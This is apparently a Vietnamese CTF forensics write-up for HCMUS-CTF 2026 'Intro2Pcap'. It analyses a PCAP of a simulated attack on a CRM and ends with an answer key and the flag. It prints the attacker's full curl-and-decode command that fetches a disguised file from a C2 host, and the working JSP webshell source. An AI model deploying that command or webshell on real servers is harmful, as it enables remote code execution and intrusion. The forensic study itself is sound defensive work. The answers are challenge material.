# forensics/Intro2Pcap — HCMUS-CTF 2026

> **Flag:** `HCMUS-CTF{vib3_hacking_in_big_2026__and_st1ll_h4rdc0ded_k3ys_iz_w1ld}`

---

## Tổng quan

Bài cho một file PCAP (`acme_crm_ir_capture.pcap`, ~1.5 MB, 7341 packets) mô phỏng một cuộc tấn công hoàn chỉnh vào hệ thống CRM nội bộ của công ty "Acme". Toàn bộ traffic đều là TCP trong subnet `172.28.13.0/24`.

**Attack chain:**
```
Recon (Nmap) → Fuzzing (ffuf) → RCE via Java Deserialization → Webshell → Exfiltration
```

---

## Phân tích PCAP

### Công cụ sử dụng

```bash
pip install scapy
python3 analyze.py
```

### Thống kê cơ bản

```
Total packets : 7341 (100% TCP)
Subnet        : 172.28.13.0/24
Top ports     : 8080 (web app), 9001 (C2)
```

---

## Q1 — IP của attacker?

**`172.28.13.20`**

Xác định bằng cách phân tích nguồn gốc của:
- Nmap SYN scan
- ffuf HTTP requests
- Java deserialization exploit payload
- Kết nối đến C2 server

---

## Q2 — Bao nhiêu port bị scan?

**`100`**

```python
syn_ports = set()
for p in pkts:
    if p[IP].src == '172.28.13.20' and p[TCP].flags == 0x02:  # SYN only
        syn_ports.add(p[TCP].dport)
# → 100 ports
```

Attacker dùng **Nmap top-100** (`-F`) SYN scan, User-Agent xác nhận:
```
Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)
```

---

## Q3 — Công cụ fuzzing?

**`ffuf`**

Tìm trong HTTP User-Agent từ attacker:

```
12x   ffuf/2.1.0
25x   Nmap Scripting Engine
11x   Chrome/122.0.0.0
 4x   python-requests/2.33.1
```

---

## Q4 — C2 domain:port?

**`assets-acme-cdn.com:9001`**

Trích xuất từ script `certsync.crt` (xem Q6):

```python
C2_URL = "http://assets-acme-cdn.com:9001/api/v1/telemetry"
```

Domain ngụy trang như một CDN hợp lệ của Acme.

---

## Q5 — Lệnh attacker ra lệnh victim chạy?

**`bash -c {curl,-fsSL,http://assets-acme-cdn.com:9001/assets/crm-cache.crt,-o,/opt/acme-crm/runtime/.crm-cache.crt};{grep,-v,CERTIFICATE,/opt/acme-crm/runtime/.crm-cache.crt}|{base64,-d}>/usr/local/tomcat/webapps/ROOT/uploads/.crm-cache.jsp`**

Lệnh này được nhúng bên trong **Java Deserialization payload** (Commons Collections gadget chain). Phát hiện nhờ magic bytes `\xac\xed\x00\x05` trong một POST request đến cổng 8080:

```python
for p in pkts:
    if b'\xac\xed\x00\x05' in bytes(p[Raw]):
        # Extract strings from binary payload
        strings = re.findall(b'[\x20-\x7e]{4,}', bytes(p[Raw]))
```

Lệnh thực hiện 2 bước một lúc:
1. `curl` tải file giả dạng certificate từ C2
2. Decode base64 nội dung → ghi thành JSP webshell tại `/uploads/.crm-cache.jsp`

**CVE liên quan:** `CVE-2025-24813` (Apache Tomcat partial PUT / deserialization RCE)

---

## Q6 — File độc hại đầu tiên victim tải về?

**`crm-cache.crt`**

Victim tải 2 file giả dạng certificate từ C2:

| File | Thực chất |
|---|---|
| `crm-cache.crt` | JSP Webshell |
| `certsync.crt` | Python exfiltration script |

Decode base64 từ `crm-cache.crt`:

```jsp
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    String[] command = {"/bin/sh", "-c", cmd};
    Process process = Runtime.getRuntime().exec(command);
    try (InputStream input = process.getInputStream()) {
        input.transferTo(response.getOutputStream());
    }
}
%>
```

Webshell cho phép RCE qua `?cmd=<lệnh>`.

---

## Q7 — MITRE ATT&CK Technique cho webshell?

**`T1140`** — *Deobfuscate/Decode Files or Information*

File `.crt` chứa header `-----BEGIN CERTIFICATE-----` hợp lệ nhưng phần body là base64 của mã độc, phải decode mới có webshell/script thực sự.

---

## Q8 — Nonce (hex)?

**`b7a31dc90e2445a8f0c11729`**

Tìm trong script exfiltration `certsync.crt` sau khi decode:

```python
NONCE = bytes.fromhex("b7a31dc90e2445a8f0c11729")
```

---

## Q9 — MITRE ATT&CK ID cho exfiltration?

**`T1030`** — *Data Transfer Size Limits*

Script chia file SQLite thành các chunk 384 byte rồi POST từng chunk:

```python
CHUNK_SIZE = 384
for seq in range(1, total + 1):
    chunk = encrypted[offset:offset + CHUNK_SIZE]
    # POST to C2
```

---

## Q10 — CVE attacker sử dụng?

**`CVE-2025-24813`**

Apache Tomcat RCE qua partial PUT + Java deserialization, cho phép attacker upload và thực thi payload mà không cần authentication.

---

## Giải mã dữ liệu bị đánh cắp

### Thuật toán mã hóa (từ certsync.crt)

```python
KEY   = bytes.fromhex("6a8f4b2291d57c60c5e23897a14be0d7356da8f48a73b01ee3dd14f9092a5c77")
NONCE = bytes.fromhex("b7a31dc90e2445a8f0c11729")

# SHA-256 counter-mode keystream XOR
for counter, offset in enumerate(range(0, len(plaintext), 32)):
    block = plaintext[offset:offset + 32]
    keystream = hashlib.sha256(KEY + NONCE + counter.to_bytes(4, "big")).digest()
    output.extend(byte ^ keystream[i] for i, byte in enumerate(block))
```

### Reassemble & decrypt

```python
from scapy.all import rdpcap, IP, TCP, Raw
import re, hashlib

pkts = rdpcap('acme_crm_ir_capture.pcap')
chunks = {}

for p in pkts:
    if TCP in p and Raw in p and p[TCP].dport == 9001:
        payload = bytes(p[Raw])
        if b'POST' in payload and b'telemetry' in payload:
            seq = int(re.search(rb'X-Seq:\s*(\d+)', payload).group(1))
            body = payload[payload.find(b'\r\n\r\n') + 4:]
            chunks[seq] = body

encrypted = b''.join(chunks[i] for i in sorted(chunks))
# → 24576 bytes (64 chunks × 384 bytes)

# Decrypt
output = bytearray()
for counter, offset in enumerate(range(0, len(encrypted), 32)):
    block = encrypted[offset:offset + 32]
    keystream = hashlib.sha256(KEY + NONCE + counter.to_bytes(4, "big")).digest()
    output.extend(byte ^ keystream[i] for i, byte in enumerate(block))

# Magic: 53514c69746520666f726d6174203300 → "SQLite format 3\x00" ✓
```

### Flag trong database

```sql
SELECT processor_token FROM payment_cards WHERE customer_id = 'C-6767';
-- HCMUS-CTF{vib3_hacking_in_big_2026_
```

Phần đầu flag ẩn trong field `processor_token` của customer **Jason Ho** (C-6767) với `processor_profile = 'legacy-enterprise'` — ý chỉ hệ thống cũ, hardcoded key.

Phần còn lại từ server CTF:
```
_and_st1ll_h4rdc0ded_k3ys_iz_w1ld}
```

---

## Flag hoàn chỉnh

```
HCMUS-CTF{vib3_hacking_in_big_2026__and_st1ll_h4rdc0ded_k3ys_iz_w1ld}
```

---

## Tóm tắt Q&A

| # | Câu hỏi | Đáp án |
|---|---|---|
| 1 | IP attacker | `172.28.13.20` |
| 2 | Số port bị scan | `100` |
| 3 | Tool fuzzing | `ffuf` |
| 4 | C2 domain:port | `assets-acme-cdn.com:9001` |
| 5 | Lệnh victim chạy | `bash -c {curl,...}` (full command) |
| 6 | File độc hại đầu tiên | `crm-cache.crt` |
| 7 | MITRE technique webshell | `T1140` |
| 8 | Nonce (hex) | `b7a31dc90e2445a8f0c11729` |
| 9 | MITRE technique exfil | `T1030` |
| 10 | CVE | `CVE-2025-24813` |
